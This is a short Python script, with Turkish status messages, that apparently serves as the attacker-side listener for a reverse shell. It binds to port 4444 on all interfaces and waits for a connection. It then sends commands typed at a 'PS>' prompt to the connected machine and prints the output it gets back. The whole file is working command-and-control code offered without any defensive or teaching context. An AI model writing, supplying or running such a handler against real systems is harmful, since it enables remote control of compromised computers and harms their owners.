import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind(('0.0.0.0', 4444))
s.listen(1)
print("[+] Dinleyici başlatıldı. Bağlantı bekleniyor...")
conn, addr = s.accept()
print(f"[+] Bağlantı alındı: {addr}")
while True:
    cmd = input("PS> ")
    if cmd.lower() == "exit":
        break
    conn.send(cmd.encode())
    result = conn.recv(4096).decode()
    print(result)
conn.close()